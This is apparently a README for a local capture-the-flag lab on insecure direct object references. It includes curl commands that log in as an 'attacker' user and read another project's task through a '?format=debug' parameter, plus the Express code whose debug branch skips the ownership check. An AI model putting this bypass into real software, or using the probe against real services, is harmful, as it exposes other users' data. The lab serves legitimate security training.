# Nested Resource IDOR — Hard

**Category:** 05-idor
**Flag:** `FLAG{nested_resource_idor_hard_ok}`

## Objective

Every ordinary path checks the project↔task relationship correctly
now. There's a `?format=debug` option in the docs for QA output.

## Run

```bash
./run.sh   # port 13203
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13203/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13203/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYPID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['projectId'])")

curl -s "http://localhost:13203/api/projects/$MYPID/tasks/1?format=debug" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
if (req.query.format === 'debug') {
  const task = tasks.find((t) => t.id === taskId);   // 🚨 no ownership/relationship check at all
  return res.json(task);
}
// ...the real checks are below this, never reached for format=debug
```

The debug shortcut was pasted above the authorization logic instead of
below it — a one-line ordering mistake that quietly disables every
check downstream for anyone who adds the query param.
